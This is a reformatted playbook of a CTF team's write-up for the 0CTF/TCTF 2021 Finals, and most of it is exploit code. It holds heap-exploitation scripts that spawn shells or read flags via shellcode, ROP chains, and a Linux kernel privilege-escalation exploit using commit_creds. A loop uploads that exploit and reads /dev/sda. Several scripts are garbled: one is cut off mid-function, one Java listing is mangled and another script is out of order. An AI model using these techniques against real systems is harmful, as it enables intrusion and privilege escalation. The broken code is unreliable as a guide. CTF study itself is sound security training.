# 0CTF/TCTF 2021 Finals Writeup

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-E3831636E1AE89EC`
> Repository: r3kapig/writeup
> Original path: 20211011-0ctf-finals/README.md
> Source: https://github.com/r3kapig/writeup/blob/619a9df412a98292627d4be46010065fe09f50b5/20211011-0ctf-finals/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: binary_exploitation

**Category:** `binary_exploitation`
**Subcategory:** `rop`
**Platform:** 20211011 0 CTF Finals
**Difficulty:** 

## Description

九月底和 r3kapig 的大师傅们一起打了国际比赛 TCTF/0CTF final，最终战队取得了世界排名第二，国内排名第一的好成绩，现将师傅们的 wp 整理如下，分享给大家一起学习进步~ 同时也欢迎各位大佬加入 r3kapig 的大家庭，大家一起学习进步，相互分享~ 简历请投战队邮箱：root@r3kapig.com

## Concept

九月底和 r3kapig 的大师傅们一起打了国际比赛 TCTF/0CTF final，最终战队取得了世界排名第二，国内排名第一的好成绩，现将师傅们的 wp 整理如下，分享给大家一起学习进步~ 同时也欢迎各位大佬加入 r3kapig 的大家庭，大家一起学习进步，相互分享~ 简历请投战队邮箱：root@r3kapig.com

## Objective

Reproduce the documented solution for 0CTF/TCTF 2021 Finals Writeup and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- 0VM
- Secure JIT II
- NaiveHeap
- BabaHeap

## Tools

python, pwntools, gdb, gmpy2

## Phases

### analysis: 0VM

实现了一个简单的虚拟机，只不过虚拟机的指令是做完快速傅里叶变换后的膜长拼接出来的。做逆快速傅里叶变换就能求出应有的输入。虚拟机操作的内存通过单链表方式组织，在取出之后并没有将 block 的 fd 指针位置清空，但是已经将该 block 对应 mask 置1，所以可以正常读取泄露该指针，从而计算出libc地址。同时还有逻辑问题，在向链表插入mask为0 的 block 地址时，是先将要插入的 block 地址对应的内存置空，然后再去检查该 block 对应的 mask，所以可以用该漏洞，对一个已经加入链表的 block 空间的内存进行部分写空字节。然后就是劫持链表伪造结构体，从而进行任意读写了。

```python
from pwn import *
import os

context.log_level = 'debug'

# io = process('./0VM')
# io = remote('{target_ip}', 20000)
# io = remote('{target_ip}', 20000)
libc = ELF('./libc-2.31.so')

rl = lambda	a=False		: io.recvline(a)
ru = lambda a,b=True	: io.recvuntil(a,b)
rn = lambda x			: io.recvn(x)
sn = lambda x			: io.send(x)
sl = lambda x			: io.sendline(x)
sa = lambda a,b			: io.sendafter(a,b)
sla = lambda a,b		: io.sendlineafter(a,b)
irt = lambda			: io.interactive()
dbg = lambda text=None  : gdb.attach(io, text)
# lg = lambda s,addr		: log.info('\033[1;31;40m %s --> 0x%x \033[0m' % (s,addr))
lg = lambda s			: log.info('\033[1;31;40m %s --> 0x%x \033[0m' % (s, eval(s)))
uu32 = lambda data		: u32(data.ljust(4, '\x00'))
uu64 = lambda data		: u64(data.ljust(8, '\x00'))

text ='''heapinfo
'''

def wrap(op, parm1, parm2, parm3):
	cmd = "./FFT "
	cmd += str(op) + " "
	cmd += str(parm1) + " "
	cmd += str(parm2) + " "
	for x in p64(parm3):
		cmd += str(ord(x)) + " "
	f = os.popen(cmd)
	res = f.readlines()
	final = "".join(res)
	# print final.encode('hex')
	sn(final)

def vm1_copy_data(idx1, idx2):
	wrap(1, idx1, idx2, 0)

def vm2_assi_data(idx, val):
	wrap(2, idx, 0, val)

def vm3_read_from_data(idx, val):
	wrap(3, idx, 0, val)

def vm4_write_to_data(idx, val):
	wrap(4, idx, 0, val)

def vm5_add_data(idx1, idx2):
	wrap(5, idx1, idx2, 0)

def vmf1_show_map(val):
	wrap(0xf, 1, 0, val)

def vmf2_alloc_map(val):
	wrap(0xf, 2, 0, val)

def vmf3_edit_map(val):
	wrap(0xf, 3, 0, val)

# io = process('./0VM')
io = remote('{target_ip}', 20000)
# io = remote('{target_ip}', 20000)
ru("  #\n\n")

for x in xrange(0x40):
	vmf2_alloc_map(0x82*0x10) 

vmf3_edit_map(0x82<<32 | 0)
vmf3_edit_map(0x82<<32 | 0x820+0x10)

vmf2_alloc_map(0x82*0x10)

vmf1_show_map(0x82<<32 | 0) 

libc_base = uu64(rn(8)) + 0x237d0
lg('libc_base')

mmap_addr = libc_base + 0x36f000
target_addr = mmap_addr + 8*0x83
vm2_assi_data(1, target_addr)
vm3_read_from_data(1, 0x82<<32 | 0x820*2+0x7c0)

vmf3_edit_map(0x82<<32 | 0x820*3)

vmf3_edit_map(0x82<<32 | 0x820+0x10-7) 

vmf3_edit_map(0x82<<32 | 0x820*4)

for x in xrange(4):
	vmf2_alloc_map(0x82*0x10)

io_file_jumps = libc_base + libc.sym['_IO_file_jumps']
vm2_assi_data(1, io_file_jumps)
vm3_read_from_data(1, 0x82<<32 | 0x820*4) 

vm2_assi_data(1, 0x0101010101010101)
vm3_read_from_data(1, 0x82<<32 | 0x820*4+0x10)

system_addr = libc_base + libc.sym['system']
vm2_assi_data(1, system_addr)
vm3_read_from_data(1, 0x83<<32 | 0+0x18)

stderr_addr = libc_base + libc.sym['_IO_2_1_stderr_']
vm2_assi_data(1, stderr_addr)
vm3_read_from_data(1, 0x82<<32 | 0x820*4) 

binsh = u64('/bin/sh\x00')
vm2_assi_data(1, binsh)
vm3_read_from_data(1, 0x83<<32 | 0) 

vm2_assi_data(1, 1)
vm3_read_from_data(1, 0x83<<32 | 0+0x20)

vm2_assi_data(1, 2)
vm3_read_from_data(1, 0x83<<32 | 0+0x28) 

wrap(6, 0, 0, 0)
# dbg(text)
# pause()

irt()
```

### analysis: Secure JIT II

OOB写直接ROP

```python
def exp():
    a = array(7)
    a[0] = 0x20192019
    a[10] = 0x421873 # ret
    a[11] = 0x421095 # pop rax
    a[12] = 59
    a[13] = 0x421872 # pop rdi
    a[14] = 0xa83ff0
    a[15] = 0x42159a # pop rsi
    a[16] = 0x6e69622f
    a[17] = 0x4b2582 # 0x4b24d2
    a[25] = 0x421872 # pop rdi
    a[26] = 0xa83ff4
    a[27] = 0x42159a # pop rsi
    a[28] = 0x68732f
    a[29] = 0x4b2582 # 0x4b24d2
    a[37] = 0x421872 # pop rdi
    a[38] = 0xa83ff0
    a[39] = 0x42159a # pop rsi
    a[40] = 0
    a[41] = 0x4026c1 # pop rdx
    a[42] = 0
    a[43] = 0x4ff807 #0x43430c # syscall

    # 0x4b2582 # 0x4b24d2 [rdi]=rsi; rsp+=0x38
```

### analysis: NaiveHeap

1. 漏洞点是任意地址内存中指针的一次free，可以free tache的结构体，之后就可以重复利用。 2. 重复利用tache结构体构造overlap。 3. 修改size获得unsorted bin，partial write unsorted bin的fd把main_arena的bitsmap当作head。 4. 一路往下写写到stdout，泄露libc，之后free_hook进行rop。 5. 上一部分往下覆盖路过一个指针，如果指针指向内容不能读就会segfault，可以通过写另一个 fake size，然后利用free往上面打一个tcache的结构体地址，这样保证了那个地址可读

```python
from pwn import *

context.log_level = 'debug'
context.arch = 'amd64'

# io = process('./chall', aslr=False)
# io = process('./pwn', aslr=False)
# io = remote('127.0.0.1', 4455)
io = remote('{target_ip}', 60001)
# elf = ELF('./chall')
# libc = elf.libc

rl = lambda	a=False		: io.recvline(a)
ru = lambda a,b=True	: io.recvuntil(a,b)
rn = lambda x			: io.recvn(x)
sn = lambda x			: io.send(x)
sl = lambda x			: io.sendline(x)
sa = lambda a,b			: io.sendafter(a,b)
sla = lambda a,b		: io.sendlineafter(a,b)
irt = lambda			: io.interactive()
dbg = lambda text=None  : gdb.attach(io, text)
lg = lambda s,addr		: log.info('\033[1;31;40m %s --> 0x%x \033[0m' % (s,addr))
lg = lambda s			: log.info('\033[1;31;40m %s --> 0x%x \033[0m' % (s, eval(s)))
uu32 = lambda data		: u32(data.ljust(4, '\x00'))
uu64 = lambda data		: u64(data.ljust(8, '\x00'))

text ='''heapinfo
'''

def Gift(offset):
	sl(str(0))
	sl(offset)

def Add_Del(size, content):
	sl(str(1))
	sl(str(size))
	sl(content)

Gift('-'+str(0xa0160/8))
Gift(str(0))

Add_Del(0x100, '')
Add_Del(0x200, '')
Add_Del(0x400, '')

payload = '\x00'*0x18
payload += p64(0x0001000000000000)
payload += '\x00'*0x18
payload += p64(0x0001000000000000)
payload += '\x00'*0xb8
payload += p16(0x72a0)
Add_Del(0x280, payload)
Add_Del(0x100, '\x00'*0xf0+p64(0)+p32(0x681))

payload = '\x00'*0x18
payload += p64(0x0000000100000000)
payload += '\x00'*0x18
payload += p64(0x0001000000000000)
payload += '\x00'*0xb0
payload += p16(0x73a0)
Add_Del(0x280, payload)
Add_Del(0xf0, '')
Add_Del(0x1000, '')

payload = '\x00'*0x18
payload += p64(0)
payload += '\x00'*0x18
payload += p64(0x0001000000000000)
payload += '\x00'*0x138
payload += p16(0x72a0)
Add_Del(0x280, payload)
Add_Del(0x200, '\x00'*0xf0+p64(0)+p32(0x101))

payload = '\x00'*0x78
payload += p64(0x0001000000000000)
payload += '\x00'*0x1f8
payload += p16(0x73a0)
Add_Del(0x280, payload)
Add_Del(0x400, '')

#
payload = '\x00'*0x78
payload += p64(0x0001000000000000)
payload += '\x00'*0x1f8
payload += p16(0x33f0)
Add_Del(0x280, payload)

payload = '\x00'*0x100
payload += p64(0) + p64(0x300)
Add_Del(0x400, payload)

payload = '\x00'*0x78
payload += p64(0x0000000100000000)
payload += '\x00'*0x1f0
payload += p16(0x3500)
Add_Del(0x280, payload)

payload = '\x00'*0x1a0
payload += p64(0xfbad1800)
payload += p64(0)*3
payload += p16(0x3300)
Add_Del(0x3f0, payload)

payload = '\x00'*0x58
payload += p64(0x0000000100000000)
payload += '\x00'*0x190
payload += p16(0x5b28)
Add_Del(0x280, payload)

sl('0'*0x1000)
base = uu64(rn(8)) - 0x212ca0
lg('base')

pause()

###############

# dbg()
# pause()

setcontext=0x7ffff7dc60dd-0x7ffff7d6e000+base
rdx2rdi=0x7ffff7ec2930-0x7ffff7d6e000+base
address=0x7ffff7f5cb30-0x7ffff7d6e000+base
rdi=0
rsi=address+0xc0
rdx=0x100
read=0x7ffff7e7f130-0x7ffff7d6e000+base
rsp=rsi
rbp = 153280+base
leave=371272+base
struct =p64(address)+p64(0)*3+p64(setcontext)
struct =struct.ljust(0x68, '\x00')
struct+=p64(rdi)+p64(rsi)+p64(0)*2+p64(rdx)+p64(0)*2+p64(rsp)+p64(read)

Add_Del(0x2f0, p64(rdx2rdi)+struct)
rdx = 0x000000000011c371+base# rdx+r12
sys = 0x7ffff7e7f1e5-0x7ffff7d6e000+base
rax = 304464+base
rdi = 158578+base
rsi = 161065+base
rcx = 653346+base
rax_r10 = 0x000000000005e4b7+base

rop = p64(rdi)
rop += p64(0xdddd000)
rop += p64(rsi)
rop += p64(0x1000)
rop += p64(rdx)
rop += p64(7)
rop += p64(0)
rop += p64(rcx)
rop += p64(0x22)
rop += p64(0x7ffff7e89a20-0x7ffff7d6e000+base)
rop += p64(rax)
rop += p64(0)
rop += p64(rdi)
rop += p64(0)
rop += p64(rsi)
rop += p64(0xdddd000)
rop += p64(rdx)
rop += p64(0x1000)
rop += p64(0)
rop += p64(sys)
rop += p64(0xdddd000)

sn(rop.ljust(0x100, '\x00'))

#context.log_level='debug'
sc='''
mov rax,1
mov rdi,1
mov rsi,0xdddd300
mov rdx,0x600
syscall
'''
fk='''
mov rdi,rax
mov rax,0
mov rsi,0xdddd300
mov rdx,100
syscall
mov rax,1
mov rdi,rax
syscall
'''

# flag-03387efa-0ad7-4aaa-aae0-e44021ad310a
# poc = asm(shellcraft.open(b'/home/pwn/'))+asm(shellcraft.getdents64(3, 0xdddd000 + 0x300, 0x600))+asm(sc)
poc = asm(shellcraft.open(b'/home/pwn/flag-03387efa-0ad7-4aaa-aae0-e44021ad310a'))+asm(fk)
sn(poc)

pause()

irt()
```

### analysis: BabaHeap

题目的漏洞点在于 delete 功能未清空 ptr 和 update 功能未检测 use 位，导致可以对释放后的 chunk 进行写入操作。 另外，题目的读取函数允许我们输入 size - 1 的内容，然后最后一位设置为 \0。 题目的麻烦点在于信息泄露，这里需要利用到读取函数的置 0 操作，另外题目提供的 release 版本的 libc，没有符号信息，只能凭感觉来调试。 每个 bin 入链了第一个 chunk 后，该 chunk 的 next 和 prev 也会指向 bin_head - 0x10，利用读取函数，我们能修改到已释放的 chunk 的 next，我们演示一下： 1. 我们释放掉一个 0x1b0 大小的 chunk，此时它的 next 和 prev 都指向 bin_head - 0x10： 2. 利用读取函数对该 chunk 进行写入操作： 此时，我们的 chunk next 指向了另一个 bin，恰好是 0x120 的 chunk 所在的 bin_head - 0x10 的位置。 3. 我们释放掉 0x120 的 chunk，以使得 0x00007ff51cb4bb0

```python
#encoding:utf-8
from pwn import *
import re

ip = '{target_ip}'
port = 11124
local = 0
filename = './babaheap'
libc_name = './libc.so.1'

def create_connect():
	global io, elf, libc

	elf = ELF(filename)
	context(os=elf.os, arch=elf.arch)
	
	if local:
		io = process(filename)
		libc_name = './libc.so.1'

	else:
		io = remote(ip, port)
		libc_name = './libc.so.1'

	try:
		libc = ELF(libc_name)
	except:
		pass

cc = lambda : create_connect()
s = lambda x : io.send(x)
sl = lambda x : io.sendline(x)
sla = lambda x, y: io.sendlineafter(x, y)
sa = lambda x, y: io.sendafter(x, y)
g = lambda x: gdb.attach(io, x)

r = lambda : io.recv(timeout=1)
rr = lambda x: io.recv(x, timeout=1)
rl = lambda : io.recvline(keepends=False)
ru = lambda x : io.recvuntil(x)
ra = lambda : io.recvall(timeout=1)
it = lambda : io.interactive()
cl = lambda : io.close()

def regexp_out(data):
    patterns = [
        re.compile(r'(<REDACTED_FLAG>'),
        re.compile(r'<REDACTED_FLAG>'),
        re.compile(r'<REDACTED_FLAG>'),
        re.compile(r'(<REDACTED_FLAG>'),
        re.compile(r'[0-9a-zA-Z]{8}-[0-9a-zA-Z]{3}-[0-9a-zA-Z]{5}'),
    ]

    for pattern in patterns:
        res = pattern.findall(data.decode() if isinstance(data, bytes) else data)
        if len(res) > 0:
            return str(res[0])

    return None

def allocate(size, content=b'callmecro'):
	sla(b'Command: ', b'1')
	sla(b'Size: ', str(size).encode())
	if size == len(content):
		sa(b'Content: ', content)
	else:
		sla(b'Content: ', content)

def no_send_allocate(size, content=b'callmecro'):
	sla(b'Command: ', b'1')
	sla(b'Size: ', str(size).encode())
	if size == len(content):
		s(content)
	else:
		sl(content)

def update(idx, size, content=b'callmecro'):
	sla(b'Command: ', b'2')
	sla(b'Index: ', str(idx).encode())
	sla(b'Size: ', str(size).encode())
	if size  通过 unbin，将 stdout_FILE 送上 head 位置
	allocate(0x120)

	# mov     rdx, [rdi+30h];mov     rsp, rdx;mov     rdx, [rdi+38h];jmp     rdx
	stack_mig = libc.address + 0x78D24
	ret = libc.address + 0x15292

	pop_rdi = libc.address + 0x15291
	pop_rsi = libc.address + 0x1d829
	pop_rdx = libc.address + 0x2cdda
	pop_rax = libc.address + 0x16a16
	syscall = libc.address + 0x23720
	rop_chain = libc.address + 0xb3a20

	rop = flat([
		pop_rdi, data_segment,
		pop_rsi, 0x8000,
		pop_rdx, 7,
		mprotect, rop_chain+0x40
		])
	rop += asm(shellcraft.open('/flag'))
	rop += asm(shellcraft.read(3, data_segment, 0x100))
	rop += asm(shellcraft.write(1, data_segment, 0x50))

	update(5, 0x100, rop)

	poc = flat({
    	0x30: 1,		# f->wpos
    	0x38: 1,		# f->wend
    	0x40: rop_chain, 
    	0x48: ret, 
    	0x58: stack_mig,# f->write
    	0x70: 1,		# f->buf_size
	}, filler=b'\x00', length=0x120)

	# 7 -----> 分配到 stdout_FILE
	no_send_allocate(0x120, poc)

	log.success('flag: %s', regexp_out(ru(b'}')))
	# <REDACTED_FLAG>
	cl()

if __name__ == '__main__':
	pwn()
```

### analysis: kbrop

直接当作没有ksalr，然后爆破差不多几百次能出

```cpp
#define _GNU_SOURCE
#include 
#include 
#include 
#include 
#include 
#include 
#include 
#include 
#include 
#include 
#include 
#include 
#include 
#include 
#include 
#include 
#include 
#include 
#include 
#include 
void errExit(char* msg)
{
	puts(msg);
	exit(-1);
}

struct __attribute__((__packed__)) _d
{
	uint16_t size;
	uint8_t buf[0x100];
	uint64_t rbx;
	uint64_t rbp;
	uint64_t rop[0x100];
}d;

/*
cat /proc/kallsyms | grep proc_ioctl
commit_creds _copy_from_user
ffffffffb82909b0
ffffffff97a909b0
ffffffff982909b0
ffffffff9e6909b0
ffffffff8ea909b0
ffffffff88e909b0
ffffffffba2909b0
*/

uint64_t user_cs, user_ss, user_rflags, user_sp;
void save_status()
{
	__asm__("mov user_cs, cs;"
			"mov user_ss, ss;"
			"mov user_sp, rsp;"
			"pushf;"
			"pop user_rflags;"
			);
	puts("[*]status has been saved.");
}

void spawn_shell()
{
	puts("spawn_shell");
	if(!getuid())
	{
		system("/bin/sh");
	}
	else
	{
		puts("[*]spawn shell error!");
	}
	exit(0);
}

int main()
{
	save_status();
	signal(SIGSEGV, spawn_shell);
	int fd;
	fd = open("/proc/chal",0);

	memset(d.buf, 'A', sizeof(d.buf));
	size_t i = 0;
	d.rop[i++] = 0xffffffff81001619; // pop rdi
	d.rop[i++] = 0;
	d.rop[i++] = 0xffffffff81090c20; // prepare_kernel_cred
	d.rop[i++] = 0xffffffff81000210; // mov rdi, rax
	d.rop[i++] = 0xffffffff810909b0; // commit_creds
	d.rop[i++] = 0xffffffff81b66d10; // swapgs
	d.rop[i++] = 0xffffffff8102984b; // iretq
	d.rop[i++] = (uint64_t)spawn_shell;
	d.rop[i++] = user_cs;
	d.rop[i++] = user_rflags;
	d.rop[i++] = user_sp;
	d.rop[i++] = user_ss;
	d.rop[i++] = 0x13372019;
	d.size = 0x110 + i * sizeof(uint64_t);
	puts("exploit!");
	ioctl(fd,0x666,&d);
	return 0;
}

int main2(int argc, char const *argv[])
{
	int fd;
	fd = open("/proc/chal",0);

	memset(d.buf, 'A', sizeof(d.buf));
	size_t i = 0;
	d.size = 0x100;
	puts("exploit!");
	ioctl(fd,0x666,&d);
	return 0;
}
```

### analysis: kbrop (command 2)

直接当作没有ksalr，然后爆破差不多几百次能出

```python
from pwn import *
import base64
context(log_level='info', arch='amd64')

BIN = "./fs/exp"

def exec_cmd(sh, cmd):
	sh.sendline(cmd)
	sh.recvuntil("$ ")

if __name__ == "__main__":
	# sh = ssh(host="{target_ip}", user="ctf", password=<REDACTED_SECRET>").run("/bin/sh")
	sh = process("./run.sh")
	with open(BIN, "rb") as f:
		data = f.read()
	print("upload")
	# sh.upload_data(data, "/home/ctf/exp")

	total = 0
	while True:
		if len(sh.recvuntil("~ $ ", timeout=5)) == 0:
			print("Root!")
			sh.sendline("cat /dev/sda")
			sh.interactive()
		encoded = base64.b64encode(data)
		once_size = 0x200
		count = 0
		for i in range(0, len(encoded), once_size):
			sh.sendline("echo -n \"%s\" >> benc" % (encoded[i:i+once_size].decode()))
			# print (float(i)/len(encoded))
			count += 1
		sh.sendline("cat benc | base64 -d > exp")
		sh.sendline("chmod +x exp")
		sh.sendline("./exp")
		for i in range(0, count + 2):
			sh.recvuntil("~ $ ")
		total += 1
		print(total)

	# context(log_level='error')
	sh.interactive()
```

### analysis: bali

一个 Java 的逆向题，但是并没有给 Java 字节码，而是给了 openjdk 的中间语言 IdealGraph 的表示。 大概长这样： IdealGraph 的资料并不太多，可以从 openjdk 的 wiki 找到一点点资料，像这里 有为数不多的总体性资料。 （如果了解 JVM 的 IR 的历史就会知道，事实上 JVM 的 IR 设计（openjdk），也就是 Ideal Graph 的设计和 v8 的 sea of nodes 是同一个设计者，两者在整体设计上有许多相通之处。） 这个 IR 是一个图结构，每一行对应一个node ，左边是 node 自己的 ID ，"===" 右侧的 3 个数字是 input ，中括号中的是 output 。 可以从 openjdk 的源码 找到每一个 node 的具体语义，可以从代码和注释中大概看明白。 然而本体逆向的难点主要在于，整个图结构是比较大的，如果直接看，很难看明白图的结构。好在，高等级版本的 JDK ，IR dump 出来有行数信息，如本题就有，所以可以通过行数信息将每一行拆开来看，这样就可以让逆向的难度稍微降低一点。 具体的每一

Documented artifact:
1874  LoadI  ===  377  1875  1281  [[ 1871 ]]  @int[int:>=0]:exact+any *, idx=6; #int !orig=1288,1127,710,[1171],[967] !jvms: Task::f @ bci:192 (line 25)
 1870  LoadI  ===  377  1871  1283  [[ 1869 ]]  @int[int:>=0]:exact+any *, idx=6; #int !orig=1282,710,[1171],[967] !jvms: Task::f @ bci:192 (line 25)
 1871  StoreI  ===  377  1875  336  1874  [[ 1869  1870 ]]  @int[int:>=0]:exact+any *, idx=6;  Memory: @int[int:20]:NotNull:exact[0] *, idx=6; !orig=1286,1125,729,[1140] !jvms: Task::f @ bci:193 (line 25)
 1868  LoadI  ===  377  1869  1474  [[ 1867 ]]  @int[int:>=0]:exact+any *, idx=6; #int !orig=1568,1315,1127,710,[1171],[967] !jvms: Task::f @ bci:192 (line 25)

### analysis: bali (command 2)

一个 Java 的逆向题，但是并没有给 Java 字节码，而是给了 openjdk 的中间语言 IdealGraph 的表示。 大概长这样： IdealGraph 的资料并不太多，可以从 openjdk 的 wiki 找到一点点资料，像这里 有为数不多的总体性资料。 （如果了解 JVM 的 IR 的历史就会知道，事实上 JVM 的 IR 设计（openjdk），也就是 Ideal Graph 的设计和 v8 的 sea of nodes 是同一个设计者，两者在整体设计上有许多相通之处。） 这个 IR 是一个图结构，每一行对应一个node ，左边是 node 自己的 ID ，"===" 右侧的 3 个数字是 input ，中括号中的是 output 。 可以从 openjdk 的源码 找到每一个 node 的具体语义，可以从代码和注释中大概看明白。 然而本体逆向的难点主要在于，整个图结构是比较大的，如果直接看，很难看明白图的结构。好在，高等级版本的 JDK ，IR dump 出来有行数信息，如本题就有，所以可以通过行数信息将每一行拆开来看，这样就可以让逆向的难度稍微降低一点。 具体的每一

```python
with open('mylog.txt', 'r') as f:
    content = f.read()

which_line = 'line 20' # 这里一行一行的修改，开头两行 用 "#" 号注释掉

graph = []

def ignore(line):
    included = [
        'Add',
        'Shift',
        'Store',gg
        'Load'
    ]

    equals = []

    return False

    for x in included:
        if x in line:
            return False

    for x in equals:
        if x == line:
            return False

    return True

table = {}

for line in content.splitlines():
    if line.startswith('#'):
        continue

    if len(line.strip()) == 0:
        continue

    orig_line = line
    line = line.split(']]')[0]

    part1 = line.split('===')[0]
    print(line)
    part2 = line.split('===')[1]

    num, op = part1.split()

    ins, out = part2.split('[[')

    def to_int(x):
        if x == '_':
            return None
        else:
            return int(x)

    if 'CallStaticJava' in line:
        op = 'CallStaticJava: {}'.format(orig_line.split('#')[1].split('c=')[0])
        part2 = part2.split('(')[0] + part2.split(')')[1]

    ins, out = part2.split('[[')
    if 'returns' in line:
        ins, out = part2.split('[[')[0].split('returns')
    if 'exception' in line:
        ins, out = part2.split('[[')[0].split('exception')
    if 'ConL' in orig_line:
        con_value = orig_line.split('#')[1]

    ins = list(map(to_int, ins.split()))
    out = list(map(to_int, out.split()))

    if ignore(op):
        continue

    table[num] = op
    if 'ConL' in orig_line:
        table[num] = op + ':{}'.format(con_value)

    if not which_line in orig_line:
        continue

    print(orig_line)

    graph.append((num, op, ins, out))

with open('log.dot', 'w') as f:
    f.write('digraph {')
    printed = []
    for g in graph:
        num, op, ins, out = g
        f.write('{} [label="{} {}"]\n'.format(num, num, op))
        printed.append(num)

    out_printed = []

    for g in graph:
        num, op, ins, out = g
        for o in out:
            if o:
                f.write('{} -> {};\n'.format(num, o))
                out_printed.append((num, o))

        for i in ins:
            if i:
                if not i in printed:
                    f.write('{} [label="{} {}"]\n'.format(i, i, table[str(i)]))
                if not (i, num) in out_printed:
                    f.write('{} -> {};\n'.format(i, num))
                    out_printed.append((i, num))

    f.write('}')
```

### analysis: bali (command 3)

一个 Java 的逆向题，但是并没有给 Java 字节码，而是给了 openjdk 的中间语言 IdealGraph 的表示。 大概长这样： IdealGraph 的资料并不太多，可以从 openjdk 的 wiki 找到一点点资料，像这里 有为数不多的总体性资料。 （如果了解 JVM 的 IR 的历史就会知道，事实上 JVM 的 IR 设计（openjdk），也就是 Ideal Graph 的设计和 v8 的 sea of nodes 是同一个设计者，两者在整体设计上有许多相通之处。） 这个 IR 是一个图结构，每一行对应一个node ，左边是 node 自己的 ID ，"===" 右侧的 3 个数字是 input ，中括号中的是 output 。 可以从 openjdk 的源码 找到每一个 node 的具体语义，可以从代码和注释中大概看明白。 然而本体逆向的难点主要在于，整个图结构是比较大的，如果直接看，很难看明白图的结构。好在，高等级版本的 JDK ，IR dump 出来有行数信息，如本题就有，所以可以通过行数信息将每一行拆开来看，这样就可以让逆向的难度稍微降低一点。 具体的每一

```java
static boolean f(String inp) { // thread_local + 280
        if (inp != null) {
            if (inp.length() != 21) {
                return false;
            } else if (!inp.substring(0, 5).equals("0ops{")) {
                return false;
            } else if (inp.charAt(20) == 125) // 189
                return false;
            int[] a = new int[20];
            for (int i = 5; i > 31) >>> 24) & -256))); /* 1908, 591 */
                int id1891 = (b[5] | b[7]) ^ wtf20;
                int id1888 = id1891 + b[10] + b[11]; int id1883 = id1888 - ((((id1888 >> 31) >>> 24) + id1888) & -256);
                int temp1872 = a[0] ^ id1883;
                for (int j = 0; j < 14; ++j) {// unrolling?
                    a[j] = a[j + 1];// a[4] = a[5]; /* 1871 */ a[5] = a[6]; /* 1869 */ /* ... */ a[17] = a[18];
                }// guess: loop unrolling 24 - 26
                a[14] = temp1872; /* 1844 */

            } /* 997: phi 1844(745) */
            if (a[14] != 155 || a[0] != 187||a[12] != 106||a[8] != 131||a[2] != 20||a[1] != 169||a[10] != 239||a[5] != 94||a[11] != 63||a[3] != 23||a[7] != 117||a[6] != 107||a[13] != 112||a[4] != 100||a[9] != 108) { 
                return false;
            } else {
                return true;
            }
        }
        return false;
        /* some code here */
    }
```

### analysis: halfhalf

逆向部分： PoW部分验证输入的前四字节的的sha256的后3字节与输出的内容相同。 Magic Word部分将输入直接与常量比对，直接提取出来即可,为🐶🍐🍳🏠🐣💀💺👈👉🏁🦅🔥🪓👃🎶📄。 程序先初始化了质数p和q,和一个上限1=v40 c=(rand()2)*9*2 否则c= (rand()2)*9，然后输出pow(c,65537,p*q) 3. 输出旧的v40，然后重新随机生成一个v40 4. 若输入的是v40则输出flag 否则退出程序 5. 退出 crypto部分： 由于\*9和\*9\*2最大的区别是是否为平方数，那么在pow下，我们计算一个雅可比符号就可以判断他和v40的大小，从而二分法逼近

```python
import hashlib,itertools,string
from pwn import *
from sympy import *
import gmpy2
#context.log_level="debug"

#io=process("./debug")
io=remote("{target_ip}",34567)

# pass pow
def pass_pow():

    io.recvuntil(" ")
io.writeline("1")
io.recvuntil("🔒:")
oo=str(io.readline().strip(),encoding="utf8")
n=convert_emoji_to_number(oo)

# get v40 and reset
io.recvuntil("> ")
io.writeline("3")
oo=str(io.readline().strip(),encoding="utf8")
v40=convert_emoji_to_number(oo)
print("v40:",v40)
print("##")

# io func
def convert_number_to_emoji(number):
    d="🍐🍳🎶🏁🏠🐣🐶👃👈👉💀💺📄🔥🦅🪓"
    result=""
    tmp=number
    while tmp!=0:
        result=d[tmp%16]+result
        tmp=(tmp>>4)
    return result

def put_up(v40):
    io.recvuntil("> ")
    io.writeline("2")
    io.recvuntil("❔:")
    io.writeline(convert_number_to_emoji(v40))
    checkstr=str(io.readline().strip(),encoding="utf8")
    check_c=convert_emoji_to_number(checkstr)
    #print(v40,convert_number_to_emoji(v40))
    #print(check_c)
    #print(gmpy2.jacobi(check_c,n))
    return gmpy2.jacobi(check_c,n)

up=13407807929942597099574024998205846127479365820592393377723561443721764030073546976801874298166903427690031858186486050853753882811946569946433649006084095
down=13

while up-down>1:
    newp=up-((up-down)//2)
    print(newp)
    if put_up(newp)==1:
        up=newp
    else:
        down=newp

print(up)
print(down)

# get v40 and reset
'''
io.recvuntil("> ")
io.writeline("3")
oo=str(io.readline().strip(),encoding="utf8")
v40=convert_emoji_to_number(oo)
print("v40:",v40)
print("##")'''

# get flag
io.recvuntil("> ")
io.writeline("4")
io.recvuntil("🔑: ")
io.writeline(convert_number_to_emoji(up))
io.interactive()
```

### analysis: buggyLoader

题目需要结合二次反序列化get flag，同时序列化的数据需要满足IndexController类中的限制： 生成序列化数据：

```javascript
String name = objectInputStream.readUTF();
int year = objectInputStream.readInt();
if (name.equals("0CTF/TCTF") && year == 2021) {
    objectInputStream.readObject();
}
```

### analysis: buggyLoader (command 2)

题目需要结合二次反序列化get flag，同时序列化的数据需要满足IndexController类中的限制： 生成序列化数据：

```javascript
ByteArrayOutputStream bos = new ByteArrayOutputStream();
ObjectOutputStream oss = null;
oss = new ObjectOutputStream(bos);
oss.writeUTF("0CTF/TCTF");
oss.writeInt(2021);
oss.writeObject(obj);
oss.flush();
byte[] bytes = bos.toByteArray();
bos.close();

String hex = Utils.bytesTohexString(bytes);
```

## Source

- Repository: `r3kapig/writeup`
- Path: `20211011-0ctf-finals/README.md`
- Commit: `619a9df412a98292627d4be46010065fe09f50b5`
- URL: https://github.com/r3kapig/writeup/blob/619a9df412a98292627d4be46010065fe09f50b5/20211011-0ctf-finals/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
